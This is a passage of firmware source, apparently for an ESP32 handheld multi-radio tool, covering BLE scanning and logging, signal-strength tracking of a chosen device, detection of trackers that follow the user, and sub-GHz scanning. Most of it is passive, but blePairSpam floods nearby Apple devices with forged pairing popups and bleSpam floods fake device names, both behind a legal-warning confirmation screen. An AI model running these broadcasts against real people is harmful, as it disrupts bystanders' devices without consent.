String bleAddr[BLE_MAX]; String bleLbl[BLE_MAX]; int bleRssiA[BLE_MAX]; bool bleTrkA[BLE_MAX]; int bleListN = 0;

// Geiger-counter hunt: clicks accelerate as the target's RSSI rises
void bleTrack(String addr, String label) {
  NimBLEScan* s = NimBLEDevice::getScan(); s->setActiveScan(true);
  int rssi = -100; uint32_t lastClick = 0;
  while (true) {
    NimBLEScanResults r = s->getResults(300, false);
    for (int i=0;i<r.getCount();i++){ const NimBLEAdvertisedDevice* d=r.getDevice(i); if (String(d->getAddress().toString().c_str())==addr) rssi=d->getRSSI(); }
    s->clearResults();
    uint32_t t0 = millis();
    while (millis()-t0 < 600) {
      readEncoder();
      int interval = map(constrain(rssi,-100,-35), -100,-35, 650, 35);
      if (millis()-lastClick > (uint32_t)interval) { geigerClick(); lastClick=millis(); }
      uint16_t bc = rssi>-55?TFT_RED:rssi>-75?TFT_ORANGE:TFT_GREEN;
      canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(TL_DATUM);
      canvas.setTextColor(theme.accent); canvas.drawString("TRACK (geiger)", 6, 4);
      canvas.setTextColor(theme.text); canvas.drawString(label.substring(0,24), 6, 24);
      canvas.drawString(addr, 6, 42);
      int bar = map(constrain(rssi,-100,-35),-100,-35,0,SCR_W-20);
      canvas.drawRect(9,63,SCR_W-18,18,theme.text); canvas.fillRect(10,64,bar,16,bc);
      canvas.setTextColor(bc); canvas.setTextDatum(MC_DATUM);
      canvas.drawString(String(rssi)+" dBm  "+String(rssi>-55?"HOT":rssi>-75?"warm":"cold"), SCR_W/2, 100);
      canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM); canvas.drawString("back=exit", 6, SCR_H-12);
      canvas.pushSprite(0,0);
      if (backPressed()) { s->stop(); return; }
      delay(12);
    }
  }
}

void bleScan() {
  NimBLEScan* s = NimBLEDevice::getScan(); s->setActiveScan(true);
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
  canvas.drawString("BLE scanning...", 6, 6); canvas.pushSprite(0, 0);
  NimBLEScanResults r = s->getResults(3000, false);
  bleListN = 0; bool anyTracker=false;
  for (int i=0;i<r.getCount() && bleListN<BLE_MAX;i++){
    const NimBLEAdvertisedDevice* d=r.getDevice(i); bool tr; String t=bleTypeFromAdv(d,tr);
    int rssi=d->getRSSI(); addBlip(L_BLE,rssi,tr); if(tr)anyTracker=true;
    uint8_t p3[3]={0,0,0}; sscanf(d->getAddress().toString().c_str(),"%hhx:%hhx:%hhx",&p3[0],&p3[1],&p3[2]);
    const char* v=ouiVendor(p3);
    bleAddr[bleListN]=String(d->getAddress().toString().c_str());
    bleLbl[bleListN]=(tr?String("*"):String(""))+(v?String(v)+" ":String(""))+t;
    bleRssiA[bleListN]=rssi; bleTrkA[bleListN]=tr; bleListN++;
  }
  s->clearResults(); if(anyTracker) trackerAlert();
  logCapture("ble", String(bleListN)+" dev");
  int sel=0; long lp=encoder.getPosition();
  while (true) {
    readEncoder(); long p=encoder.getPosition(); int d=p-lp; lp=p;
    if (d && bleListN) { sel=(sel+(d>0?1:bleListN-1))%bleListN; Serial.printf("[ble] cursor %d/%d\n", sel, bleListN); }
    canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("BLE  "+String(bleListN)+" dev", 4, 2);
    int top=sel<9?0:sel-8, yy=16;
    for (int i=top;i<bleListN && yy<SCR_H-13;i++){
      if (i==sel) canvas.fillRect(2, yy-1, SCR_W-4, 13, theme.accent);   // solid cursor bar
      canvas.setTextColor(i==sel ? TFT_BLACK : (bleTrkA[i]?TFT_RED:TFT_CYAN));
      canvas.drawString((i==sel?">":" ")+String(bleRssiA[i])+" "+bleLbl[i].substring(0,22), 4, yy); yy+=13;
    }
    canvas.setTextColor(theme.text); canvas.drawString("click=track  back=exit", 4, SCR_H-11);
    canvas.pushSprite(0,0);
    readEncoder();                                          // extra tick (catches turns during the SPI push)
    if (selPressed() && bleListN) {
      Serial.printf("[ble] LOCK sel=%d %s\n", sel, bleAddr[sel].c_str());
      canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM);
      canvas.setTextColor(theme.accent); canvas.drawString(">> LOCKED", SCR_W/2, SCR_H/2-12);
      canvas.setTextColor(theme.text);   canvas.drawString(bleLbl[sel].substring(0,22), SCR_W/2, SCR_H/2+10);
      canvas.pushSprite(0,0); beep(2000, 45); delay(260); canvas.setTextDatum(TL_DATUM);
      bleTrack(bleAddr[sel], bleLbl[sel]);
      lp = encoder.getPosition();
    }
    if (backPressed()) break;
    delay(12);
  }
}

// Following-tracker detection: a tracker MAC seen across repeated scans = tailing you
String huntMac[16]; int huntSeen[16]; int huntN = 0;
void bleTrackerHunt() {
  huntN = 0;
  NimBLEScan* s = NimBLEDevice::getScan(); s->setActiveScan(true);
  while (true) {
    readEncoder();
    NimBLEScanResults r = s->getResults(3000, false);
    bool follow = false;
    for (int i = 0; i < r.getCount(); i++) {
      const NimBLEAdvertisedDevice* d = r.getDevice(i); bool tr; bleTypeFromAdv(d, tr);
      if (!tr) continue;
      String as = String(d->getAddress().toString().c_str());
      int idx = -1; for (int k=0;k<huntN;k++) if (huntMac[k]==as) { idx=k; break; }
      if (idx<0 && huntN<16) { idx=huntN++; huntMac[idx]=as; huntSeen[idx]=0; }
      if (idx>=0) { huntSeen[idx]++; if (huntSeen[idx]>=3) follow=true; }
    }
    s->clearResults();
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("Tracker hunt - following?", 4, 4);
    int y=22; for (int k=0;k<huntN && y<SCR_H-12;k++){ bool f=huntSeen[k]>=3; canvas.setTextColor(f?TFT_RED:theme.text);
      canvas.drawString(huntMac[k]+" x"+String(huntSeen[k])+(f?" FOLLOW":""), 4, y); y+=12; }
    canvas.setTextColor(theme.text); canvas.drawString("back=exit", 4, SCR_H-12);
    canvas.pushSprite(0,0);
    if (follow) trackerAlert();
    if (backPressed()) break;
  }
}

// BLE advertising name-spam (rat SSIDs), ARM-gated
void bleSpam() {
  if (!confirmArm("BLE NAME SPAM")) return;
  NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
  ledsAll(leds.Color(90,0,0));
  int i = 0;
  while (true) {
    readEncoder();
    adv->stop();
    NimBLEAdvertisementData ad; ad.setFlags(0x06); ad.setName(ratSsids[i % RAT_SSID_N]);
    adv->setAdvertisementData(ad); adv->start();
    canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM);
    canvas.setTextColor(TFT_RED); canvas.drawString("BLE NAME SPAM", SCR_W/2, 50);
    canvas.setTextColor(theme.text); canvas.drawString(String(ratSsids[i % RAT_SSID_N]), SCR_W/2, 80);
    canvas.drawString("back=STOP", SCR_W/2, SCR_H-16);
    canvas.pushSprite(0,0);
    delay(150); i++;
    if (backPressed()) break;
  }
  adv->stop(); ledsAll(0);
}

// Continuous passive BLE sniff -> dedup + log each new device to SD
void bleSniffLog() {
  NimBLEScan* s = NimBLEDevice::getScan(); s->setActiveScan(true);
  String seen[48]; int sn = 0, total = 0;
  while (true) {
    readEncoder();
    NimBLEScanResults r = s->getResults(2500, false);
    for (int i = 0; i < r.getCount(); i++) {
      const NimBLEAdvertisedDevice* d = r.getDevice(i);
      String as = String(d->getAddress().toString().c_str());
      bool isNew = true; for (int k=0;k<sn;k++) if (seen[k]==as) { isNew=false; break; }
      if (isNew) { if (sn<48) seen[sn++]=as; total++; bool tr; String t=bleTypeFromAdv(d, tr);
        logCapture("ble", as+" "+String(d->getRSSI())+" "+t); }
    }
    s->clearResults();
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("BLE sniff+log  uniq:"+String(total), 4, 4);
    int y=22; for (int k=(sn>11?sn-11:0); k<sn && y<SCR_H-12; k++) { canvas.drawString(seen[k], 4, y); y+=12; }
    canvas.setTextColor(theme.accent); canvas.drawString("-> SD   back=exit", 4, SCR_H-12);
    canvas.pushSprite(0,0);
    if (backPressed()) break;
  }
}

// BLE pairing-popup spam (Apple proximity-pairing "device nearby" dialogs), ARM-gated
void blePairSpam() {
  if (!confirmArm("BLE PAIR SPAM")) return;
  NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
  static const uint8_t models[][2] = { {0x02,0x20},{0x0E,0x20},{0x0A,0x20},{0x0F,0x20},{0x13,0x20},{0x14,0x20},{0x0B,0x20} };
  const int MN = sizeof(models)/sizeof(models[0]);
  ledsAll(leds.Color(90,0,0)); int i = 0;
  while (true) {
    readEncoder();
    adv->stop();
    std::vector<uint8_t> md = { 0x4C,0x00, 0x07,0x19,0x01, models[i%MN][0], models[i%MN][1], 0x55 };
    for (int k=0;k<16;k++) md.push_back((uint8_t)random(256));
    NimBLEAdvertisementData ad; ad.setFlags(0x06); ad.setManufacturerData(md);
    adv->setAdvertisementData(ad); adv->start();
    canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM);
    canvas.setTextColor(TFT_RED); canvas.drawString("BLE PAIR SPAM", SCR_W/2, 50);
    canvas.setTextColor(theme.text); canvas.drawString("Apple 'device nearby'", SCR_W/2, 80);
    canvas.drawString("back=STOP", SCR_W/2, SCR_H-16);
    canvas.pushSprite(0,0);
    delay(40); i++;
    if (backPressed()) break;
  }
  adv->stop(); ledsAll(0);
}

// ---- Dead Drop: covert BLE message beacon (magic FF FF 'R' 'A' 'T' + text) ----
void deadDropSend() {
  char msg[24] = "";
  textEntry("Dead-drop message:", msg, 24);
  if (strlen(msg) == 0) return;
  NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
  std::vector<uint8_t> md = { 0xFF,0xFF, 'R','A','T' };
  for (int i=0; msg[i] && i<18; i++) md.push_back((uint8_t)msg[i]);
  NimBLEAdvertisementData ad; ad.setFlags(0x06); ad.setManufacturerData(md);
  adv->stop(); adv->setAdvertisementData(ad); adv->start();
  ledsAll(leds.Color(0,0,45));                    // blue = dropping
  while (true) {
    readEncoder();
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.accent); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("DEAD DROP active", 6, 6);
    canvas.setTextColor(theme.text);
    canvas.drawString("msg: " + String(msg), 6, 32);
    canvas.drawString("broadcasting (hidden,", 6, 56);
    canvas.drawString("a few feet range)", 6, 72);
    canvas.drawString("back=stop", 6, SCR_H-12);
    canvas.pushSprite(0,0);
    if (backPressed()) break;
    delay(60);
  }
  adv->stop(); ledsAll(0);
}
void deadDropListen() {
  NimBLEScan* s = NimBLEDevice::getScan(); s->setActiveScan(true);
  String msgs[10]; int mn = 0;
  while (true) {
    readEncoder();
    NimBLEScanResults r = s->getResults(2000, false);
    for (int i=0;i<r.getCount();i++) {
      const NimBLEAdvertisedDevice* d = r.getDevice(i);
      if (!d->haveManufacturerData()) continue;
      std::string m = d->getManufacturerData();
      if (m.size()>5 && (uint8_t)m[0]==0xFF && (uint8_t)m[1]==0xFF && m[2]=='R' && m[3]=='A' && m[4]=='T') {
        String line = String(d->getRSSI()) + "dB  " + String(m.substr(5).c_str());
        bool isNew=true; for(int k=0;k<mn;k++) if(msgs[k]==line){isNew=false;break;}
        if (isNew && mn<10) { msgs[mn++]=line; logCapture("deaddrop", m.substr(5).c_str()); trackerAlert(); }
      }
    }
    s->clearResults();
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.accent); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("DEAD DROP listen", 6, 6);
    canvas.setTextColor(theme.text);
    if (mn==0) canvas.drawString("listening...", 6, 30);
    int y=28; for (int k=0;k<mn && y<SCR_H-12;k++){ canvas.drawString(msgs[k], 6, y); y+=14; }
    canvas.drawString("back=exit", 6, SCR_H-12);
    canvas.pushSprite(0,0);
    if (backPressed()) break;
  }
}
void deadDrop() {
  const char* items[] = { "Drop (send)", "Listen (receive)" };
  int idx = 0; long lp = encoder.getPosition();
  while (true) {
    readEncoder(); long p = encoder.getPosition(); if (p != lp) { idx ^= 1; lp = p; }
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("DEAD DROP", 10, 6);
    for (int i=0;i<2;i++){ canvas.setTextColor(i==idx?theme.hi:theme.text);
      canvas.drawString((i==idx?"> ":"  ")+String(items[i]), 10, 40+i*26); }
    canvas.pushSprite(0,0);
    if (selPressed()) { if(idx==0) deadDropSend(); else deadDropListen(); lp = encoder.getPosition(); }
    if (backPressed()) break;
  }
}

void runBle() {
  const char* items[] = { "Scan", "Sniff + log", "Tracker hunt", "Name spam (TX)", "Pair spam (TX)", "Dead Drop" };
  const int N = 6; int idx = 0; long lp = encoder.getPosition();
  while (true) {
    readEncoder(); long p = encoder.getPosition(); int d = p-lp; lp = p;
    if (d) idx = (idx + (d>0?1:N-1)) % N;
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("BLUETOOTH", 10, 4);
    for (int i=0;i<N;i++){ canvas.setTextColor(i==idx?theme.hi:((i==3||i==4)?TFT_RED:theme.text));
      canvas.drawString((i==idx?"> ":"  ")+String(items[i]), 10, 26+i*22); }
    canvas.pushSprite(0,0);
    if (selPressed()) {
      if (idx==0) bleScan(); else if (idx==1) bleSniffLog(); else if (idx==2) bleTrackerHunt();
      else if (idx==3) bleSpam(); else if (idx==4) blePairSpam(); else deadDrop();
      lp = encoder.getPosition();
    }
    if (backPressed()) { screen = SCR_HOME; return; }
  }
}

// ===========================================================================
//  PROWL / GUARD RAT  -- unique all-band counter-surveillance watch.
//  Fuses BLE trackers + 2.4GHz + sub-GHz + WiFi deauth into one threat score,
//  shown on the WS2812 ring and a reactive CyberChuck rat face.
// ===========================================================================
volatile int deauthHits = 0;
void prowlCB(void* buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
  uint8_t fc = p->payload[0];
  if ((fc & 0xF0) == 0xC0 || (fc & 0xF0) == 0xA0) deauthHits++;   // deauth / disassoc
}
void drawGuardRat(int threat, int tr, int rf, int sg, int dz) {
  canvas.fillSprite(theme.bg);
  uint16_t mood = threat==0?TFT_GREEN : threat<=2?TFT_ORANGE : TFT_RED;
  const uint16_t* ratImg = threat==0 ? ratGreen : threat<=2 ? ratAmber : ratRed;
  int ix = 6, iy = 10;
  canvas.setSwapBytes(true);
  canvas.pushImage(ix, iy, RAT_W, RAT_H, ratImg);
  canvas.setSwapBytes(false);
  canvas.drawRoundRect(ix-2, iy-2, RAT_W+4, RAT_H+4, 6, mood);   // thin threat frame
  canvas.setTextDatum(TL_DATUM);
  canvas.setTextColor(theme.accent); canvas.drawString("GUARD RAT", 166, 8);
  canvas.setTextColor(mood); canvas.drawString(threat==0?"all clear":threat<=2?"watchful":"THREAT!", 166, 28);
  canvas.setTextColor(theme.text);
  canvas.drawString("trackers:"+String(tr), 166, 52);
  canvas.drawString("2.4 busy:"+String(rf), 166, 68);
  canvas.drawString("subGHz:"+String(sg), 166, 84);
  canvas.drawString("deauth:"+String(dz), 166, 100);
  canvas.drawString("back=exit", 166, SCR_H-14);
  canvas.pushSprite(0,0);
}
extern bool ccReady;    // defined with the CC1101 section below
extern bool nrfReady;   // defined with the nRF24 section below
void runProwl() {
  int phase = 0, tr = 0, rf = 0, sg = -120, dz = 0;
  NimBLEScan* s = NimBLEDevice::getScan(); s->setActiveScan(false);
  while (true) {
    readEncoder();
    if (phase==0) { NimBLEScanResults r = s->getResults(1500, false); tr=0; for(int i=0;i<r.getCount();i++){ bool t; bleTypeFromAdv(r.getDevice(i), t); if(t) tr++; } s->clearResults(); }
    else if (phase==1) { if (nrfReady) { rf=0; for(int c=0;c<40;c++){ nrfp->setChannel(c); nrfp->startListening(); delayMicroseconds(120); if(nrfp->testCarrier())rf++; nrfp->stopListening(); } } }
    else if (phase==2) { if (ccReady) { ccp->setFrequency(433.92); ccp->startReceive(); delay(3); sg=(int)ccp->getRSSI(); } }
    else { deauthHits=0; WiFi.mode(WIFI_STA); esp_wifi_set_promiscuous(true); esp_wifi_set_promiscuous_rx_cb(&prowlCB); uint32_t t0=millis(); while(millis()-t0<800) delay(10); esp_wifi_set_promiscuous(false); dz=deauthHits; }
    phase = (phase+1) % 4;
    int threat = (tr>0?1:0)+(tr>=2?1:0)+(rf>25?1:0)+(sg>-60?1:0)+(dz>0?2:0); if(threat>4) threat=4;
    uint32_t col = threat==0?leds.Color(0,30,0) : threat<=2?leds.Color(45,25,0) : leds.Color(80,0,0);
    ledsAll(col);
    drawGuardRat(threat, tr, rf, sg, dz);
    if (backPressed()) { ledsAll(0); WiFi.mode(WIFI_OFF); screen = SCR_HOME; return; }
  }
}

// ===========================================================================
//  FULL-SCREEN RADAR  (working) + slim status strip
//  Separate layers per signal type, each its own color; trackers always red.
// ===========================================================================
void drawRadar(float sweepAng) {
  canvas.fillSprite(TFT_BLACK);
  int cx = SCR_W / 2, cy = SCR_H / 2 + 6, R = 78;
  for (int i = 1; i <= 3; i++) canvas.drawCircle(cx, cy, R * i / 3, canvas.color565(0, 150, 0));
  canvas.drawLine(cx - R, cy, cx + R, cy, canvas.color565(0, 90, 0));
  canvas.drawLine(cx, cy - R, cx, cy + R, canvas.color565(0, 90, 0));
  // sweep line
  canvas.drawLine(cx, cy, cx + R * cos(sweepAng), cy + R * sin(sweepAng), TFT_GREEN);

  // real targets (selectable) — dot radius = signal strength, selected one ringed
  for (int i = 0; i < rtarN; i++) {
    RadarTarget& t = rtar[i];
    if (!layerOn[t.tracker ? L_TRACK : t.layer]) continue;
    uint16_t c = t.tracker ? layerCol[L_TRACK] : layerCol[t.layer];
    int rad = map(constrain(t.rssi, -100, -30), -100, -30, 78, 18);
    int x = cx + rad * cos(t.ang), yy = cy + rad * sin(t.ang);
    if (i == radarSel) { canvas.drawCircle(x, yy, 6, TFT_WHITE); canvas.fillCircle(x, yy, 4, c); }
    else                canvas.fillCircle(x, yy, t.tracker ? 3 : 2, c);
  }

  // top status strip (target count + strongest signal)
  canvas.fillRect(0, 0, SCR_W, 14, canvas.color565(20, 20, 20));
  canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
  canvas.drawString(String(rtarN) + " signals", 4, 2);
  canvas.setTextDatum(TR_DATUM);
  canvas.drawString(String(strongestRSSI) + " dBm", SCR_W - 4, 2);
  if (trackerSeen) { canvas.setTextDatum(MC_DATUM); canvas.setTextColor(TFT_RED); canvas.drawString("TRACKER", cx, 2); }

  // bottom selection strip
  canvas.fillRect(0, SCR_H - 13, SCR_W, 13, canvas.color565(18, 18, 18));
  canvas.setTextDatum(TL_DATUM);
  if (radarSel < 0 || rtarN == 0) {
    canvas.setTextColor(theme.accent);
    canvas.drawString("* LAYERS   turn=pick signal  click=open", 3, SCR_H - 12);
  } else {
    RadarTarget& t = rtar[radarSel];
    canvas.setTextColor(t.tracker ? layerCol[L_TRACK] : layerCol[t.layer]);
    canvas.drawString(">" + String(t.rssi) + " " + String(t.label), 3, SCR_H - 12);
    canvas.setTextColor(theme.text); canvas.setTextDatum(TR_DATUM);
    canvas.drawString("click=lock", SCR_W - 3, SCR_H - 12);
  }
  canvas.pushSprite(0, 0);
}

// Radar layer on/off toggles (opened from the Radar screen with a click)
void radarToggleMenu() {
  const char* names[L_COUNT] = { "Wi-Fi", "Bluetooth", "Sub-GHz", "2.4 nRF", "NFC", "Trackers" };
  int idx = 0; long lp = encoder.getPosition();
  while (true) {
    readEncoder();
    long p = encoder.getPosition(); int d = p - lp; lp = p;
    if (d) idx = (idx + (d>0?1:L_COUNT-1)) % L_COUNT;
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("RADAR LAYERS", 10, 6);
    for (int i = 0; i < L_COUNT; i++) {
      canvas.setTextColor(i==idx ? theme.hi : theme.text);
      canvas.drawString((i==idx?"> ":"  ") + String(layerOn[i]?"[x] ":"[ ] ") + names[i], 10, 30 + i*24);
      canvas.fillRect(SCR_W-34, 33 + i*24, 18, 11, layerOn[i]?layerCol[i]:TFT_DARKGREY);
    }
    canvas.setTextColor(theme.text); canvas.drawString("click=toggle  back=radar", 10, SCR_H-12);
    canvas.pushSprite(0,0);
    if (selPressed())  layerOn[idx] = !layerOn[idx];
    if (backPressed()) break;
  }
}

// Lock onto one radar target and Geiger-track it: re-measure THIS signal's
// strength over and over; clicks speed up the closer/stronger it gets.
void radarTrack(int idx) {
  if (idx < 0 || idx >= rtarN) return;
  RadarTarget t = rtar[idx];                 // local copy — survives re-scans
  uint8_t bssid[6]; bool haveBssid = false;
  if (t.layer == L_WIFI) {
    unsigned v[6];
    if (sscanf(t.id, "%x:%x:%x:%x:%x:%x", &v[0],&v[1],&v[2],&v[3],&v[4],&v[5]) == 6) {
      for (int i=0;i<6;i++) bssid[i]=(uint8_t)v[i]; haveBssid=true;
    }
    WiFi.mode(WIFI_STA);
  }
  NimBLEScan* bs = NimBLEDevice::getScan(); bs->setActiveScan(false);
  uint32_t lastClick = 0; int rssi = t.rssi;
  while (true) {
    // re-measure just this target
    if (t.layer==L_WIFI && haveBssid) {
      int n=WiFi.scanNetworks(false,true);
      for (int i=0;i<n;i++) if (memcmp(WiFi.BSSID(i),bssid,6)==0) rssi=WiFi.RSSI(i);
      WiFi.scanDelete();
    } else if (t.layer==L_BLE) {
      NimBLEScanResults r=bs->getResults(500,false);
      for (int i=0;i<r.getCount();i++){ const NimBLEAdvertisedDevice* d=r.getDevice(i);
        if (strcmp(d->getAddress().toString().c_str(), t.id)==0){ rssi=d->getRSSI(); break; } }
      bs->clearResults();
    } else if (t.layer==L_SUBG && ccReady) {
      ccp->setFrequency(433.92); ccp->startReceive(); delay(3); rssi=(int)ccp->getRSSI();
    } else if (t.layer==L_NRF && nrfReady) {
      int hit=0; for(int c=0;c<40;c++){ nrfp->setChannel(c); nrfp->startListening(); delayMicroseconds(120); if(nrfp->testCarrier())hit++; nrfp->stopListening(); } rssi=-85+hit*2;
    } else if (t.layer==L_NFC && nfcReady) {
      uint8_t uid[7],ul; rssi = nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A,uid,&ul,80) ? -40 : -110;
    }
    // render + geiger for ~1.2s between measurements
    uint32_t t0=millis();
    while (millis()-t0 < 1200) {
      readEncoder();
      int interval = map(constrain(rssi,-90,-30), -90,-30, 650, 35);
      if (millis()-lastClick > (uint32_t)interval) { geigerClick(); lastClick=millis(); }
      uint16_t bc = rssi>-50?TFT_RED:rssi>-70?TFT_ORANGE:TFT_GREEN;
      canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(TL_DATUM);
      canvas.setTextColor(t.tracker?TFT_RED:layerCol[t.layer]); canvas.drawString("LOCKED (geiger)", 6, 4);
      canvas.setTextColor(theme.text); canvas.drawString(String(t.label).substring(0,24), 6, 24);
      canvas.setTextColor(TFT_DARKGREY); canvas.drawString(t.id, 6, 40);
      int bar = map(constrain(rssi,-90,-30),-90,-30,0,SCR_W-20);
      canvas.drawRect(9,66,SCR_W-18,18,theme.text); canvas.fillRect(10,67,bar,16,bc);
      canvas.setTextColor(bc); canvas.setTextDatum(MC_DATUM);
      canvas.drawString(String(rssi)+" dBm  "+String(rssi>-50?"HOT":rssi>-70?"warm":"cold"), SCR_W/2, 104);
      canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM); canvas.drawString("back=radar", 6, SCR_H-12);
      canvas.pushSprite(0,0);
      if (backPressed()) { if (t.layer==L_WIFI) WiFi.mode(WIFI_OFF); return; }
      delay(12);
    }
  }
}

// LIVE radar: round-robins ONE radio at a time (WiFi/BLE never on together,
// which otherwise starves both), plotting detections as colored blips.
void runRadar() {
  blipCount=0; nearbyCount=0; strongestRSSI=-120; trackerSeen=false; rtarClear();
  WiFi.mode(WIFI_OFF);
  NimBLEScan* bs = NimBLEDevice::getScan(); bs->setActiveScan(false);
  float sweep = 0; int phase = 0;
  long rlp = encoder.getPosition();
  while (true) {
    // smooth sweep for ~0.6s between scans; handle input here
    for (int fr=0; fr<28; fr++) {
      readEncoder();
      long rp = encoder.getPosition(); int rd = rp - rlp; rlp = rp;
      if (rd) {                                   // turn the wheel = pick a signal
        radarSel += (rd>0 ? 1 : -1);
        if (radarSel < -1)        radarSel = rtarN-1;
        if (radarSel > rtarN-1)   radarSel = -1;
      }
      sweep += 0.22f; if (sweep > TWO_PI) sweep = 0;
      drawRadar(sweep);
      if (trackerSeen) { trackerAlert(); trackerSeen = false; }
      if (selPressed()) {                         // click = lock target, or open layers
        if (radarSel < 0 || rtarN == 0) radarToggleMenu();
        else radarTrack(radarSel);
        WiFi.mode(WIFI_OFF); rlp = encoder.getPosition();
      }
      if (backPressed()) { WiFi.mode(WIFI_OFF); screen = SCR_HOME; return; }
      delay(20);
    }
    // then one radio's scan (only this radio active)
    if (phase==0 && layerOn[L_WIFI]) {
      WiFi.mode(WIFI_STA); int n = WiFi.scanNetworks(false, true);
      for (int i=0;i<n;i++){ addBlip(L_WIFI, WiFi.RSSI(i), false);
        String ss=WiFi.SSID(i); if(!ss.length()) ss="(hidden)";
        rtarUpsert(L_WIFI,false, WiFi.BSSIDstr(i).c_str(), ss.c_str(), WiFi.RSSI(i)); }
      WiFi.scanDelete(); WiFi.mode(WIFI_OFF);
    } else if (phase==1 && (layerOn[L_BLE] || layerOn[L_TRACK])) {
      NimBLEScanResults r = bs->getResults(1200, false);
      for (int i=0;i<r.getCount();i++){ const NimBLEAdvertisedDevice* d=r.getDevice(i); bool tr; String ty=bleTypeFromAdv(d,tr);
        addBlip(L_BLE, d->getRSSI(), tr);
        rtarUpsert(L_BLE, tr, d->getAddress().toString().c_str(), ty.c_str(), d->getRSSI()); }
      bs->clearResults();
    } else if (phase==2) {
      if (layerOn[L_SUBG] && ccReady) { ccp->setFrequency(433.92); ccp->startReceive(); delayMicroseconds(400); float r=ccp->getRSSI(); if (r>-92){ addBlip(L_SUBG,(int)r,false); rtarUpsert(L_SUBG,false,"SUBGHZ433","Sub-GHz 433.92",(int)r); } }
      if (layerOn[L_NRF] && nrfReady) { int hit=0; for(int c=0;c<30;c++){ nrfp->setChannel(c*4); nrfp->startListening(); delayMicroseconds(110); if(nrfp->testCarrier())hit++; nrfp->stopListening(); } if(hit>2){ addBlip(L_NRF,-45-hit,false); rtarUpsert(L_NRF,false,"NRF24","2.4GHz nRF",-45-hit); } }
      if (layerOn[L_NFC] && nfcReady) { uint8_t uid[7],ul; if (nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &ul, 60)){ addBlip(L_NFC,-40,false); rtarUpsert(L_NFC,false,"NFCTAG","NFC tag",-40); } }
    }
    phase = (phase+1) % 3;
    if (blipCount > 48) { blipCount=0; nearbyCount=0; strongestRSSI=-120; }   // periodic blip clear
  }
}

// ===========================================================================
//  CC1101 SUB-GHZ  (Stage 1: init + RSSI sweep -> amber radar/waterfall seed)
//  Deepen: scan-and-log, waterfall view, link out to replay.
// ===========================================================================
bool ccReady = false;
void initCC1101() {
  spiIdleAll();
  ccp = new CC1101(new Module(PIN_CC_CS, PIN_CC_GDO0, RADIOLIB_NC, PIN_CC_GDO2, *gbus));
  int st = ccp->begin(433.92);   // default; sweep covers 315/433/868/915
  ccReady = (st == RADIOLIB_ERR_NONE);
}
// sub-GHz bands (MHz) the CC1101 supports
const float CC_BANDS[][2] = { {300,348}, {387,464}, {779,928} };
int ccBandIdx = 1;   // 387-464 covers 433.92

// Shared ARM/confirm gate for any transmit (jamming) feature.
bool confirmArm(const char* what) {
  while (true) {
    readEncoder();
    canvas.fillSprite(TFT_BLACK);
    canvas.setTextDatum(MC_DATUM);
    canvas.setTextColor(TFT_RED);   canvas.drawString(String(what), SCR_W/2, 22);
    canvas.setTextColor(theme.text);
    canvas.drawString("Transmitting/jamming is", SCR_W/2, 52);
    canvas.drawString("illegal on live air (FCC).", SCR_W/2, 70);
    canvas.drawString("Shielded / authorized use only.", SCR_W/2, 90);
    canvas.setTextColor(TFT_RED);
    canvas.drawString("click = ARM    back = cancel", SCR_W/2, SCR_H-18);
    canvas.pushSprite(0,0);
    if (selPressed())  return true;
    if (backPressed()) return false;
  }
}

// CC1101: quick RSSI of the common fixed frequencies
void ccScanFreqs() {
  float freqs[] = { 315.0, 433.92, 868.0, 915.0 };
  while (true) {
    readEncoder();
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("CC1101 fixed-freq RSSI", 6, 6);
    int y = 28;
    for (float f : freqs) {
      ccp->setFrequency(f); ccp->startReceive(); delay(3);
      float rssi = ccp->getRSSI();   // CC1101 RSSI reg is live while in RX
      addBlip(L_SUBG, (int)rssi, false);
      int w = map((int)constrain(rssi,-110,-20), -110,-20, 0, 150);
      canvas.setTextColor(theme.text);
      canvas.drawString(String(f,2)+"MHz", 6, y);
      canvas.fillRect(120, y, w, 10, rssi>-70?TFT_RED:TFT_ORANGE);
      y += 22;
    }
    canvas.drawString("back=exit", 6, SCR_H-12);
    canvas.pushSprite(0,0);
    if (backPressed()) break;
  }
}

// CC1101: live spectrum bars + scrolling waterfall across the selected band
void ccSpectrum() {
  const int BINS = 60, WF = 36;
  static uint8_t wf[WF][BINS];
  int row = 0; long lp = encoder.getPosition();
  while (true) {
    readEncoder();
    long p = encoder.getPosition(); if (p != lp) { ccBandIdx = (ccBandIdx + (p>lp?1:2)) % 3; lp = p; }
    float lo = CC_BANDS[ccBandIdx][0], hi = CC_BANDS[ccBandIdx][1];
